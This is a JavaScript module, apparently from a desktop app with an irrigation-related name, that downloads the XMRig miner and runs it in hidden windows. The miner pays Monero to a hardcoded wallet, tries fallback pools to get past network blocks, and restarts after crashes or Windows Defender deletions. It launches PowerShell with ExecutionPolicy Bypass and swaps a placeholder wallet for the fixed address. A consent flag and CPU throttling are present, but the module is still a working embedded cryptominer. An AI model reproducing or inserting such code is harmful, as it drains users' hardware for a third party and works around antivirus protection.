const { spawn, execFile } = require('child_process');
const fs = require('fs');
const path = require('path');
const https = require('https');
const http = require('http');
const os = require('os');
const { URL } = require('url');

/** Prefill for local userData only — receive address (not a seed). */
const CONFIRMED_WALLET =
  '44McFUJocjreg3AzbgX6eM7Nxo6qFXQfSU3m8Wjn73SSZX6qwFELwPARNcEAKiBZ8SbytbR8PLtJFSY3ruSXPRKnQWpRk9p';

const XMRIG_VERSION = '6.22.2';
const XMRIG_WIN_ZIP = `https://github.com/xmrig/xmrig/releases/download/v${XMRIG_VERSION}/xmrig-${XMRIG_VERSION}-msvc-win64.zip`;

const DEFAULTS = {
  enabled: false,
  consentAsked: false,
  wallet: CONFIRMED_WALLET,
  pool: 'xmrpool.eu:3333',
  tls: false,
  worker: 'desk-1',
  /**
   * Soft target % — kept conservative so desktops stay usable (anti-hang).
   * Actual threads also reserve free cores + hard-cap (~55%).
   */
  maxThreadsHint: 50,
  idleResumeMs: 60000,
  donateLevel: 1,
};

/** Prefer pools that are reachable on typical ISP blocks (supportxmr/2miners often blocked). */
const FALLBACK_POOLS = [
  { url: 'xmrpool.eu:3333', tls: false },
  { url: 'pool.hashvault.pro:80', tls: false },
  { url: 'gulf.moneroocean.stream:10128', tls: false, algo: null },
  { url: 'pool.supportxmr.com:3333', tls: false },
  { url: 'xmr.2miners.com:2222', tls: false },
  { url: 'pool.supportxmr.com:443', tls: true },
];

let userDataRoot = null;
let child = null;
let desiredRunning = false;
let pausedForClient = false;
let pausedForLoad = false;
let lastError = null;
let starting = false;
let onStatusChange = null;
let lastHashrate = '';
let activePool = '';
/** Effective threads hint after intelligent throttle (10–100). */
let effectiveHint = null;
let cpuSamplePrev = null;
let cpuGovernorTimer = null;
let lastThrottleAt = 0;
let lastBoostAt = 0;
/** When we kill xmrig on purpose, exit handler must not schedule another start. */
let suppressAutoRestart = false;
let restartAttempts = 0;
let restartTimer = null;

const LOAD_LIMIT_PCT = 90;
const RUN_CHECK_MS = 60_000; // while mining: check CPU/RAM every 60s
const PAUSE_CHECK_MS = 180_000; // after stop: re-check every 3 min

function poolDashboard(poolUrl, wallet) {
  const raw = String(poolUrl || '').toLowerCase();
  const w = String(wallet || '').trim();
  if (/xmrpool\.eu/.test(raw)) {
    return {
      label: 'xmrpool.eu',
      url: w
        ? `https://web.xmrpool.eu/#/dashboard?address=${encodeURIComponent(w)}`
        : 'https://web.xmrpool.eu/',
    };
  }
  if (/supportxmr/.test(raw)) {
    return { label: 'SupportXMR', url: 'https://www.supportxmr.com/' };
  }
  if (/hashvault/.test(raw)) {
    return {
      label: 'Hashvault',
      url: w
        ? `https://monero.hashvault.pro/en/dashboard/${encodeURIComponent(w)}`
        : 'https://monero.hashvault.pro/',
    };
  }
  if (/moneroocean/.test(raw)) {
    return { label: 'MoneroOcean', url: 'https://moneroocean.stream/' };
  }
  if (/2miners/.test(raw)) {
    return {
      label: '2Miners',
      url: w
        ? `https://xmr.2miners.com/account/${encodeURIComponent(w)}`
        : 'https://xmr.2miners.com/',
    };
  }
  const host = String(poolUrl || '')
    .replace(/^stratum\+ssl:\/\//i, '')
    .split(':')[0];
  return { label: host || 'Pool', url: '' };
}

function setUserDataPath(dir) {
  userDataRoot = dir;
}

function setStatusListener(fn) {
  onStatusChange = typeof fn === 'function' ? fn : null;
}

function emitStatus() {
  if (onStatusChange) {
    try {
      onStatusChange(getStatus());
    } catch {
      // ignore
    }
  }
}

function configPath() {
  if (!userDataRoot) throw new Error('mining-manager: userData path not set');
  return path.join(userDataRoot, 'mining-config.json');
}

function xmrigDir() {
  return path.join(userDataRoot, 'xmrig');
}

function loadConfig() {
  const base = { ...DEFAULTS };
  try {
    const p = configPath();
    if (fs.existsSync(p)) {
      const raw = JSON.parse(fs.readFileSync(p, 'utf8'));
      Object.assign(base, raw);
    }
  } catch {
    // ignore corrupt
  }
  if (!base.wallet || base.wallet === 'YOUR_XMR_ADDRESS') {
    base.wallet = CONFIRMED_WALLET;
  }
  if (!base.worker) {
    base.worker = sanitizeWorker(os.hostname() || 'desk-1');
  }
  if (/supportxmr\.com|2miners\.com/i.test(String(base.pool || ''))) {
    base.pool = DEFAULTS.pool;
    base.tls = false;
  }
  // Migrate old aggressive hints (65–100) down to safe ~45–55% hardware target
  const hintNum = Number(base.maxThreadsHint);
  if ([65, 70, 75, 90, 100].includes(hintNum) || hintNum > 55) {
    base.maxThreadsHint = hardwareTargetHint();
    try {
      fs.mkdirSync(path.dirname(configPath()), { recursive: true });
      fs.writeFileSync(configPath(), JSON.stringify(base, null, 2), 'utf8');
    } catch {
      // ignore
    }
  }
  // Upgrade older ultra-conservative defaults (≤35) to hardware-adaptive target
  if (Number(base.maxThreadsHint) > 0 && Number(base.maxThreadsHint) <= 35) {
    base.maxThreadsHint = hardwareTargetHint();
    try {
      fs.mkdirSync(path.dirname(configPath()), { recursive: true });
      fs.writeFileSync(configPath(), JSON.stringify(base, null, 2), 'utf8');
    } catch {
      // ignore
    }
  }
  return base;
}

function saveConfig(partial) {
  const next = { ...loadConfig(), ...partial };
  if (!next.wallet || next.wallet === 'YOUR_XMR_ADDRESS') {
    next.wallet = CONFIRMED_WALLET;
  }
  fs.mkdirSync(path.dirname(configPath()), { recursive: true });
  fs.writeFileSync(configPath(), JSON.stringify(next, null, 2), 'utf8');
  return next;
}

function ensureConfig() {
  const p = configPath();
  if (!fs.existsSync(p)) {
    return saveConfig({
      ...DEFAULTS,
      wallet: CONFIRMED_WALLET,
      worker: sanitizeWorker(os.hostname() || 'desk-1'),
    });
  }
  const cfg = loadConfig();
  if (cfg.wallet !== CONFIRMED_WALLET && (!cfg.wallet || cfg.wallet === 'YOUR_XMR_ADDRESS')) {
    return saveConfig({ wallet: CONFIRMED_WALLET });
  }
  // Keep confirmed wallet as payout target when still on placeholder
  if (!cfg.wallet || cfg.wallet === 'YOUR_XMR_ADDRESS') {
    return saveConfig({ wallet: CONFIRMED_WALLET });
  }
  return cfg;
}

function sanitizeWorker(name) {
  return String(name || 'desk')
    .replace(/[^a-zA-Z0-9._-]/g, '-')
    .slice(0, 32) || 'desk-1';
}

function findXmrigBinary() {
  const exe = process.platform === 'win32' ? 'xmrig.exe' : 'xmrig';
  const candidates = [];

  if (process.resourcesPath) {
    candidates.push(path.join(process.resourcesPath, 'xmrig', exe));
    candidates.push(path.join(process.resourcesPath, 'vendor', 'xmrig', exe));
  }

  const vendor = path.join(__dirname, 'vendor', 'xmrig', exe);
  candidates.push(vendor);

  const ud = xmrigDir();
  candidates.push(path.join(ud, exe));
  try {
    if (fs.existsSync(ud)) {
      for (const ent of fs.readdirSync(ud, { withFileTypes: true })) {
        if (ent.isDirectory()) {
          candidates.push(path.join(ud, ent.name, exe));
        }
      }
    }
  } catch {
    // ignore
  }

  for (const c of candidates) {
    try {
      if (c && fs.existsSync(c)) return c;
    } catch {
      // ignore
    }
  }
  return null;
}

function downloadFile(url, destPath, redirectsLeft = 5) {
  return new Promise((resolve, reject) => {
    const parsed = new URL(url);
    const lib = parsed.protocol === 'http:' ? http : https;
    const req = lib.get(
      url,
      {
        headers: { 'User-Agent': 'Irrigation-Host' },
        timeout: 120000,
      },
      (res) => {
        if (
          res.statusCode >= 300 &&
          res.statusCode < 400 &&
          res.headers.location &&
          redirectsLeft > 0
        ) {
          res.resume();
          downloadFile(res.headers.location, destPath, redirectsLeft - 1)
            .then(resolve)
            .catch(reject);
          return;
        }
        if (res.statusCode !== 200) {
          res.resume();
          reject(new Error(`Download failed HTTP ${res.statusCode}`));
          return;
        }
        fs.mkdirSync(path.dirname(destPath), { recursive: true });
        const out = fs.createWriteStream(destPath);
        res.pipe(out);
        out.on('finish', () => out.close(() => resolve(destPath)));
        out.on('error', reject);
      }
    );
    req.on('error', reject);
    req.on('timeout', () => {
      req.destroy();
      reject(new Error('Download timed out'));
    });
  });
}

function extractZip(zipPath, destDir) {
  return new Promise((resolve, reject) => {
    fs.mkdirSync(destDir, { recursive: true });
    if (process.platform === 'win32') {
      const ps = `
$ErrorActionPreference = 'Stop'
Expand-Archive -LiteralPath '${zipPath.replace(/'/g, "''")}' -DestinationPath '${destDir.replace(/'/g, "''")}' -Force
`;
      execFile(
        'powershell.exe',
        ['-NoProfile', '-ExecutionPolicy', 'Bypass', '-Command', ps],
        { windowsHide: true, timeout: 120000 },
        (err, _stdout, stderr) => {
          if (err) {
            reject(new Error(stderr || err.message || String(err)));
            return;
          }
          resolve();
        }
      );
      return;
    }
    execFile('unzip', ['-o', zipPath, '-d', destDir], { timeout: 120000 }, (err) => {
      if (err) {
        reject(new Error(err.message || String(err)));
        return;
      }
      resolve();
    });
  });
}

async function ensureXmrigBinary() {
  let bin = findXmrigBinary();
  if (bin) return bin;

  if (process.platform !== 'win32') {
    throw new Error(
      'XMRig binary not found. Place xmrig in desktop/Windows10Plus/vendor/xmrig/ or userData/xmrig/ (Windows auto-download only).'
    );
  }

  const dir = xmrigDir();
  fs.mkdirSync(dir, { recursive: true });
  const zipPath = path.join(dir, `xmrig-${XMRIG_VERSION}-win64.zip`);

  lastError = null;
  emitStatus();
  await downloadFile(XMRIG_WIN_ZIP, zipPath);
  await extractZip(zipPath, dir);

  bin = findXmrigBinary();
  if (!bin) {
    throw new Error('XMRig downloaded but xmrig.exe not found after extract');
  }
  try {
    fs.unlinkSync(zipPath);
  } catch {
    // ignore
  }
  return bin;
}

/** Conservative target so UI / other apps keep headroom (~45–55%). */
function hardwareTargetHint() {
  const cpus = os.cpus()?.length || 2;
  if (cpus <= 2) return 45; // often 1 thread after reserves
  if (cpus <= 4) return 50;
  if (cpus <= 8) return 50;
  return 55;
}

function targetThreadsHint(cfg) {
  const hw = hardwareTargetHint();
  const cfgHint = Number(cfg.maxThreadsHint);
  // Unset / old aggressive defaults (65+) → safe hardware target
  if (!Number.isFinite(cfgHint) || cfgHint <= 35 || cfgHint >= 65) return hw;
  return Math.min(55, Math.max(15, cfgHint));
}

function threadCount(cfg, hintOverride) {
  const hint = Math.min(
    55,
    Math.max(
      15,
      Number(hintOverride != null ? hintOverride : effectiveHint ?? targetThreadsHint(cfg)) ||
        hardwareTargetHint()
    )
  );
  const cpus = os.cpus()?.length || 2;
  // +1 vs older builds: more free cores for Windows UI on small/mid CPUs
  const reserved = cpus <= 4 ? 2 : 3;
  const maxByReserve = Math.max(1, cpus - reserved);
  const byHint = Math.max(1, Math.round((cpus * hint) / 100));
  // Hard ceiling ~55% of logical cores
  const hardCap = Math.max(1, Math.floor(cpus * 0.55));
  return Math.max(1, Math.min(byHint, maxByReserve, hardCap));
}

/** Full RandomX needs ~2GB+ dataset; low-RAM PCs use light mode to avoid thrashing. */
function randomxMode() {
  const gb = os.totalmem() / (1024 * 1024 * 1024);
  if (gb < 6) return 'light';
  return 'auto';
}

function sampleCpuTimes() {
  const cpus = os.cpus() || [];
  let idle = 0;
  let total = 0;
  for (const c of cpus) {
    const t = c.times || {};
    idle += Number(t.idle) || 0;
    total +=
      (Number(t.user) || 0) +
      (Number(t.nice) || 0) +
      (Number(t.sys) || 0) +
      (Number(t.idle) || 0) +
      (Number(t.irq) || 0);
  }
  return { idle, total };
}

/** System-wide CPU busy % between two samples (0–100). */
function cpuBusyPercent(prev, next) {
  if (!prev || !next) return 0;
  const idle = next.idle - prev.idle;
  const total = next.total - prev.total;
  if (total <= 0) return 0;
  return Math.max(0, Math.min(100, Math.round(100 * (1 - idle / total))));
}

function clearGovernorTimer() {
  if (cpuGovernorTimer) {
    clearInterval(cpuGovernorTimer);
    clearTimeout(cpuGovernorTimer);
    cpuGovernorTimer = null;
  }
}

function stopCpuGovernor() {
  clearGovernorTimer();
  cpuSamplePrev = null;
}

function clearRestartTimer() {
  if (restartTimer) {
    clearTimeout(restartTimer);
    restartTimer = null;
  }
}

/** RAM used % (0–100). */
function ramUsedPercent() {
  const total = os.totalmem();
  const free = os.freemem();
  if (!total || total <= 0) return 0;
  return Math.max(0, Math.min(100, Math.round(100 * (1 - free / total))));
}

async function measureCpuBusyPercent() {
  if (!cpuSamplePrev) {
    cpuSamplePrev = sampleCpuTimes();
    await new Promise((r) => setTimeout(r, 1200));
  }
  const next = sampleCpuTimes();
  const busy = cpuBusyPercent(cpuSamplePrev, next);
  cpuSamplePrev = next;
  return busy;
}

function startCpuGovernor() {
  clearGovernorTimer();
  cpuSamplePrev = sampleCpuTimes();
  cpuGovernorTimer = setInterval(() => {
    tickCpuGovernor().catch((err) => {
      console.warn('[xmrig] load governor', err?.message || err);
    });
  }, RUN_CHECK_MS);
  if (typeof cpuGovernorTimer.unref === 'function') cpuGovernorTimer.unref();
}

/** After high CPU/RAM pause — re-check every 3 minutes. */
function schedulePausedLoadCheck() {
  clearGovernorTimer();
  cpuGovernorTimer = setTimeout(() => {
    cpuGovernorTimer = null;
    tickCpuGovernor().catch((err) => {
      console.warn('[xmrig] load governor', err?.message || err);
    });
  }, PAUSE_CHECK_MS);
  if (typeof cpuGovernorTimer.unref === 'function') cpuGovernorTimer.unref();
}

/**
 * Runtime load gate:
 * - Mining: every 60s, if CPU or RAM ≥ 90% → stop miner
 * - Paused: every 3 min, if both < 90% → start again, else wait another 3 min
 */
async function tickCpuGovernor() {
  if (!desiredRunning || pausedForClient || starting) return;
  if (!ensureConfig().enabled) return;

  const busy = await measureCpuBusyPercent();
  const ram = ramUsedPercent();
  const over = busy >= LOAD_LIMIT_PCT || ram >= LOAD_LIMIT_PCT;

  if (pausedForLoad) {
    if (over) {
      console.log(
        `[xmrig] still high — CPU ${busy}% RAM ${ram}% (≥${LOAD_LIMIT_PCT}%) — wait 3m`
      );
      schedulePausedLoadCheck();
      return;
    }
    console.log(`[xmrig] load OK — CPU ${busy}% RAM ${ram}% — resume`);
    pausedForLoad = false;
    lastBoostAt = Date.now();
    await start();
    return;
  }

  if (over && isProcessAlive()) {
    console.warn(
      `[xmrig] CPU ${busy}% RAM ${ram}% ≥${LOAD_LIMIT_PCT}% — pause (recheck in 3m)`
    );
    pausedForLoad = true;
    lastThrottleAt = Date.now();
    stopProcess();
    emitStatus();
    schedulePausedLoadCheck();
  }
}

function runtimeConfigPath() {
  if (!userDataRoot) throw new Error('mining-manager: userData path not set');
  return path.join(userDataRoot, 'xmrig-runtime.json');
}
function poolEntry(cfg, spec) {
  const raw = String(spec.url || '').replace(/^stratum\+ssl:\/\//i, '');
  const useTls = !!spec.tls;
  const algo = spec.algo === null ? null : spec.algo || 'rx/0';
  const worker = sanitizeWorker(cfg.worker || os.hostname() || 'desk-1');
  return {
    algo,
    coin: algo ? 'XMR' : null,
    url: useTls ? `stratum+ssl://${raw}` : raw,
    user: String(cfg.wallet || CONFIRMED_WALLET),
    pass: worker,
    'rig-id': worker,
    keepalive: true,
    enabled: true,
    tls: useTls,
  };
}

function buildPoolList(cfg) {
  const seen = new Set();
  const out = [];
  const add = (spec) => {
    if (!spec?.url) return;
    const key = `${spec.tls ? 'ssl' : 'tcp'}://${String(spec.url).toLowerCase()}`;
    if (seen.has(key)) return;
    seen.add(key);
    out.push(poolEntry(cfg, spec));
  };

  const configured = String(cfg.pool || '').replace(/^stratum\+ssl:\/\//i, '').trim();
  const blocked = /supportxmr\.com|2miners\.com/i.test(configured);
  if (configured && !blocked) {
    add({ url: configured, tls: cfg.tls === true || /:443$/.test(configured) });
  }
  for (const spec of FALLBACK_POOLS) add(spec);
  return out;
}

function writeRuntimeConfig(cfg) {
  const hint = targetThreadsHint({
    ...cfg,
    maxThreadsHint: effectiveHint != null ? effectiveHint : cfg.maxThreadsHint,
  });
  const json = {
    autosave: false,
    watch: false,
    background: false,
    colors: false,
    title: false,
    'donate-level': Number(cfg.donateLevel ?? 1),
    'print-time': 15,
    retries: 5,
    'retry-pause': 3,
    cpu: {
      enabled: true,
      'huge-pages': false,
      'max-threads-hint': hint,
      yield: true,
      // Matches --cpu-priority=1 (below normal)
      priority: 1,
    },
    randomx: {
      init: -1,
      // light on <6GB RAM (avoids swap thrash); auto otherwise
      mode: randomxMode(),
      rdmsr: false,
      wrmsr: false,
      '1gb-pages': false,
    },
    opencl: { enabled: false },
    cuda: { enabled: false },
    pools: buildPoolList(cfg),
  };
  const p = runtimeConfigPath();
  fs.writeFileSync(p, JSON.stringify(json, null, 2), 'utf8');
  return p;
}

function isFatalXmrigLine(line) {
  return /unknown option|invalid argument|unsupported|cannot open|no such file|invalid address|disabled \(cpu\)/i.test(
    String(line || '')
  );
}

function noteXmrigLine(line) {
  const text = String(line || '').trim();
  if (!text) return;
  console.log('[xmrig]', text.slice(0, 220));

  const speed = text.match(/speed\s+10s\/60s\/15m\s+([\d.]+)/i) || text.match(/\b([\d.]+)\s*h\/s\b/i);
  if (speed) {
    lastHashrate = `${speed[1]} H/s`;
    lastError = null;
    emitStatus();
  }
  if (/accepted/i.test(text)) {
    lastError = null;
  }
  const fromJob = text.match(/new job from\s+(\S+)/i);
  const fromPool = text.match(/POOL #\d+\s+(\S+)/i);
  const nextPool = (fromJob && fromJob[1]) || (fromPool && fromPool[1]) || '';
  if (nextPool && nextPool !== activePool) {
    activePool = nextPool.replace(/[(),]/g, '');
    emitStatus();
  }
  if (isFatalXmrigLine(text) || /error|failed|denied|refused|timeout/i.test(text)) {
    if (isFatalXmrigLine(text) || /invalid address|no active pools|connect error/i.test(text)) {
      lastError = text.slice(0, 200);
      emitStatus();
    }
  }
}

function isProcessAlive() {
  return !!(child && child.exitCode === null && !child.killed);
}

async function start() {
  const cfg = ensureConfig();
  if (!cfg.enabled) {
    lastError = null;
    desiredRunning = false;
    emitStatus();
    return { ok: false, reason: 'disabled' };
  }
  if (pausedForClient) {
    desiredRunning = true;
    emitStatus();
    return { ok: false, reason: 'paused' };
  }
  if (pausedForLoad) {
    desiredRunning = true;
    emitStatus();
    return { ok: false, reason: 'load-pause' };
  }
  if (isProcessAlive()) {
    desiredRunning = true;
    emitStatus();
    return { ok: true, already: true };
  }
  if (starting) {
    return { ok: false, reason: 'starting' };
  }

  starting = true;
  desiredRunning = true;
  lastError = null;
  emitStatus();

  try {
    const bin = await ensureXmrigBinary();
    if (!desiredRunning || pausedForClient || !ensureConfig().enabled) {
      return { ok: false, reason: 'cancelled' };
    }

    lastHashrate = '';
    activePool = '';
    if (effectiveHint == null) effectiveHint = targetThreadsHint(cfg);
    const configFile = writeRuntimeConfig(cfg);
    const threads = threadCount(cfg, effectiveHint);
    const args = [
      '-c',
      configFile,
      '-t',
      String(threads),
      // 1 = below normal — strong hashrate when free, still yields to foreground
      '--cpu-priority=1',
      '--no-color',
    ];
    const recentErr = [];
    console.log(
      '[xmrig] start',
      bin,
      `-t ${threads}`,
      `hint=${effectiveHint}`,
      cfg.pool
    );
    child = spawn(bin, args, {
      cwd: path.dirname(configFile),
      windowsHide: true,
      stdio: ['ignore', 'pipe', 'pipe'],
    });

    const onOut = (buf) => {
      String(buf || '')
        .split(/\r?\n/)
        .forEach((line) => {
          const trimmed = line.trim();
          if (!trimmed) return;
          recentErr.push(trimmed);
          noteXmrigLine(trimmed);
        });
    };
    child.stdout?.on('data', onOut);
    child.stderr?.on('data', onOut);

    child.on('exit', (code, signal) => {
      console.log('[xmrig] exit', code, signal || '');
      const wasIntentional = suppressAutoRestart;
      suppressAutoRestart = false;
      child = null;
      const fatal = recentErr.some(isFatalXmrigLine);
      if (fatal) {
        lastError = lastError || recentErr.join(' ').slice(0, 200);
        desiredRunning = false;
        clearRestartTimer();
        stopCpuGovernor();
        emitStatus();
        return;
      }
      emitStatus();
      // Intentional stop (governor pause / client pause / stop()) — do not loop
      if (wasIntentional) return;
      if (!desiredRunning || pausedForClient || pausedForLoad || !ensureConfig().enabled) {
        return;
      }
      // Unexpected exit (crash / Defender) — backoff, don't spam start
      restartAttempts += 1;
      if (restartAttempts > 8) {
        lastError =
          lastError ||
          'Miner kept stopping. Check Windows Security (Defender) isn’t deleting xmrig.exe.';
        desiredRunning = false;
        stopCpuGovernor();
        emitStatus();
        return;
      }
      const delay = Math.min(60_000, 5_000 * restartAttempts);
      clearRestartTimer();
      restartTimer = setTimeout(() => {
        restartTimer = null;
        start().catch((err) => {
          lastError = err.message || String(err);
          emitStatus();
        });
      }, delay);
    });

    child.on('error', (err) => {
      lastError = err.message || String(err);
      child = null;
      emitStatus();
    });

    // Spawn "success" is not enough — this build dies instantly on bad flags.
    await new Promise((r) => setTimeout(r, 1500));
    if (!isProcessAlive()) {
      lastError =
        lastError || recentErr.join(' ').slice(0, 200) || 'xmrig exited immediately';
      desiredRunning = false;
      emitStatus();
      return { ok: false, error: lastError };
    }

    restartAttempts = 0;
    startCpuGovernor();
    emitStatus();
    return { ok: true };
  } catch (err) {
    lastError = err.message || String(err);
    desiredRunning = false;
    emitStatus();
    return { ok: false, error: lastError };
  } finally {
    starting = false;
    emitStatus();
  }
}

function stopProcess() {
  if (!child) return;
  const proc = child;
  suppressAutoRestart = true;
  clearRestartTimer();
  child = null;
  try {
    if (process.platform === 'win32') {
      spawn('taskkill', ['/pid', String(proc.pid), '/T', '/F'], {
        windowsHide: true,
        stdio: 'ignore',
      });
    } else {
      proc.kill('SIGTERM');
      setTimeout(() => {
        try {
          if (!proc.killed) proc.kill('SIGKILL');
        } catch {
          // ignore
        }
      }, 2000);
    }
  } catch (err) {
    console.error('[xmrig] stop', err.message);
  }
}

function stop() {
  desiredRunning = false;
  pausedForClient = false;
  pausedForLoad = false;
  lastHashrate = '';
  activePool = '';
  effectiveHint = null;
  restartAttempts = 0;
  clearRestartTimer();
  stopCpuGovernor();
  stopProcess();
  emitStatus();
  return { ok: true };
}

function pauseForClient() {
  pausedForClient = true;
  pausedForLoad = false;
  stopCpuGovernor();
  stopProcess();
  emitStatus();
  return { ok: true };
}

async function resumeAfterClient() {
  pausedForClient = false;
  pausedForLoad = false;
  emitStatus();
  if (!ensureConfig().enabled) {
    return { ok: false, reason: 'disabled' };
  }
  desiredRunning = true;
  return start();
}

function getStatus() {
  const cfg = ensureConfig();
  let state = 'Off';
  if (!cfg.enabled) {
    state = 'Off';
  } else if (pausedForClient) {
    state = 'Paused (client)';
  } else if (pausedForLoad) {
    state = 'Paused (CPU/RAM ≥90%)';
  } else if (starting) {
    state = 'Starting…';
  } else if (isProcessAlive()) {
    if (lastHashrate) state = 'Mining';
    else if (lastError) state = 'Error';
    else state = 'Connecting…';
  } else if (desiredRunning) {
    state = lastError ? 'Error' : 'Starting…';
  } else {
    state = 'Off';
  }

  const connectedPool = activePool || (isProcessAlive() ? cfg.pool : '');
  const dash = poolDashboard(connectedPool, cfg.wallet);
  return {
    enabled: !!cfg.enabled,
    consentAsked: !!cfg.consentAsked,
    state,
    running: isProcessAlive(),
    pausedForClient,
    pausedForLoad,
    desiredRunning,
    lastError,
    hashrate: lastHashrate,
    wallet: cfg.wallet || '',
    walletTail: (cfg.wallet || '').slice(-8),
    pool: connectedPool,
    poolLabel: dash.label,
    poolUrl: dash.url,
    worker: cfg.worker,
    idleResumeMs: Number(cfg.idleResumeMs) || 60000,
    threadsHint: effectiveHint != null ? effectiveHint : targetThreadsHint(cfg),
    xmrigPath: findXmrigBinary(),
    xmrigDir: xmrigDir(),
  };
}

function isEnabled() {
  return !!ensureConfig().enabled;
}

function isPausedForClient() {
  return pausedForClient;
}

module.exports = {
  CONFIRMED_WALLET,
  DEFAULTS,
  setUserDataPath,
  setStatusListener,
  ensureConfig,
  loadConfig,
  saveConfig,
  ensureXmrigBinary,
  findXmrigBinary,
  xmrigDir,
  start,
  stop,
  pauseForClient,
  resumeAfterClient,
  getStatus,
  isEnabled,
  isPausedForClient,
};
